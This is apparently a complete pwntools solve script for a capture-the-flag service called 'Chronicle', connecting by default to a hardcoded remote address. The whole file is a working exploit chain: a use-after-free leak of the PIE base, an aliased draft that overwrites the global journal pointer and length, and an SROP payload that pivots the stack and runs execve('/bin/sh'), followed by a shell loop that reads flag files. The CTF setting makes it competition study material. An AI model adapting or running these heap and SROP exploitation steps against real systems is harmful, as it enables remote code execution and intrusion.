#!/usr/bin/env python3
"""Exploit for the Chronicle CTF service.

Usage:
    python3 solve.py                 # connect to 136.71.32.116:6025
    python3 solve.py --local         # run ./run.sh locally
    python3 solve.py --local --interactive  # run locally and keep the shell open

The exploit leaks the PIE base through a freed draft reused by the display,
then abuses the missing journal draft-count check to create an alias over the
global journal pointer. That alias edits the journal's destination pointer and
length, allowing an SROP chain to pivot through the display callback.
"""

from __future__ import annotations

import argparse
from pathlib import Path
import re
import sys

from pwn import *


HOST = "136.71.32.116"
PORT = 6025
PROMPT = b"chronicle# "

# ELF-relative offsets from the bundled challenge binary.
RENDER_ENTRY = 0x1210
VECTOR_CALL = 0x30B0       # pop rax ; ret
TERMINAL_YIELD = 0x30C0    # syscall ; ret
VECTOR_SHIFT = 0x30D0      # mov rsp, rdx ; ret
BOARD_STATE = 0xB000

context.arch = "amd64"
context.log_level = "info"


def connect(args):
    if args.local:
        run_script = Path(__file__).resolve().with_name("run.sh")
        return process([str(run_script)])
    return remote(args.host, args.port)


def command(io, line: bytes, timeout: float = 10.0) -> bytes:
    """Send one line command; the current prompt has already been consumed."""
    io.sendline(line)
    return io.recvuntil(PROMPT, timeout=timeout)


def raw_command(io, line: bytes, data: bytes, timeout: float = 10.0) -> bytes:
    """Send a command followed by exactly the raw bytes read by read_block."""
    io.sendline(line)
    io.send(data)
    return io.recvuntil(PROMPT, timeout=timeout)


def parse_leak(out: bytes) -> int:
    # draft_read writes the requested bytes verbatim, followed by a newline.
    # The first eight bytes are render_entry's function pointer.
    if len(out) < 8:
        raise RuntimeError(f"short UAF leak: {out!r}")
    return u64(out[:8])


def make_payload(base: int) -> bytes:
    board = base + BOARD_STATE
    payload = bytearray(0x800)

    # display_show loads RDX from board_state + 0x48.
    # vector_shift pivots RSP to the controlled stack at board_state + 0x50.
    payload[0:8] = p64(base + VECTOR_SHIFT)
    payload[8:16] = p64(board + 0x50)
    payload[16:24] = p64(base + VECTOR_CALL)
    payload[24:32] = p64(15)  # rt_sigreturn
    payload[32:40] = p64(base + TERMINAL_YIELD)

    frame = SigreturnFrame()
    frame.rax = 59  # execve
    frame.rdi = board + 0x40 + 0x700
    frame.rsi = 0
    frame.rdx = 0
    frame.rsp = board + 0x40 + 0x7F0
    frame.rip = base + TERMINAL_YIELD
    frame.eflags = 0x202
    frame.csgsfs = 0x33
    frame_bytes = bytes(frame)
    payload[40:40 + len(frame_bytes)] = frame_bytes
    payload[0x700:0x708] = b"/bin/sh\x00"
    return bytes(payload)


def exploit(io) -> bytes:
    io.recvuntil(PROMPT, timeout=10)

    # Free a normal 0x100 draft and let display_add reuse that size class.
    command(io, b"draft add 256")
    command(io, b"draft close 0")
    command(io, b"display add")
    leak = parse_leak(command(io, b"read 0 24 8"))
    if (leak & 0xFFF) != (RENDER_ENTRY & 0xFFF):
        raise RuntimeError(f"unexpected callback leak {leak:#x}")
    base = leak - RENDER_ENTRY
    log.success(f"PIE base: {base:#x}")

    # Draft id 213 starts at 0xa408. Its size/state words overlap bundle_len
    # and the global dossier pointer at 0xa418. The current pointer's high
    # dword is not 1, so draft_amend treats this alias as an ordinary draft.
    journal_commands = b"journal add\njournal close\n" * 212 + b"journal add\n"
    io.send(journal_commands)
    for _ in range(425):
        io.recvuntil(PROMPT, timeout=10.0)

    board = base + BOARD_STATE
    raw_command(io, b"edit 213 16 8", p64(board + 0x40))
    raw_command(io, b"edit 213 24 8", p64(0x800))
    ptr_check = command(io, b"read 213 16 8")[:8]
    len_check = command(io, b"read 213 24 8")[:8]
    log.info(f"journal destination={u64(ptr_check):#x}, capacity={u64(len_check):#x}")

    payload = make_payload(base)
    applied = raw_command(io, b"apply 2048", payload)
    if b"applied" not in applied:
        raise RuntimeError(f"journal payload was rejected: {applied!r}")

    # The callback pivots into the sigreturn frame and starts /bin/sh.
    io.sendline(b"show")
    io.sendline(
        b"for f in /flag /flag.txt /home/ctf/flag /home/ctf/flag.txt "
        b"/app/flag /app/flag.txt ./flag ./flag.txt; do "
        b"[ -r \"$f\" ] && cat \"$f\"; done; echo __SHELL_READY__"
    )
    return io.recvuntil(b"__SHELL_READY__\n", timeout=15.0)


def main() -> int:
    parser = argparse.ArgumentParser(description="Chronicle CTF exploit")
    parser.add_argument("--local", action="store_true", help="run the bundled ./run.sh locally")
    parser.add_argument("--host", default=HOST)
    parser.add_argument("--port", type=int, default=PORT)
    parser.add_argument(
        "--interactive",
        action="store_true",
        help="open the shell after exploitation (combine with --local for a local shell)",
    )
    args = parser.parse_args()

    io = connect(args)
    try:
        result = exploit(io)
        if result:
            sys.stdout.buffer.write(result)
            if not result.endswith(b"\n"):
                sys.stdout.buffer.write(b"\n")
        match = re.search(rb"(?:W1|flag)\{[^}\r\n]+\}", result, re.IGNORECASE)
        if match:
            log.success(f"FLAG: {match.group().decode(errors='replace')}")
        if args.interactive:
            io.interactive()
        elif not match:
            log.warning("No flag matched; try --interactive to inspect the shell.")
    finally:
        io.close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
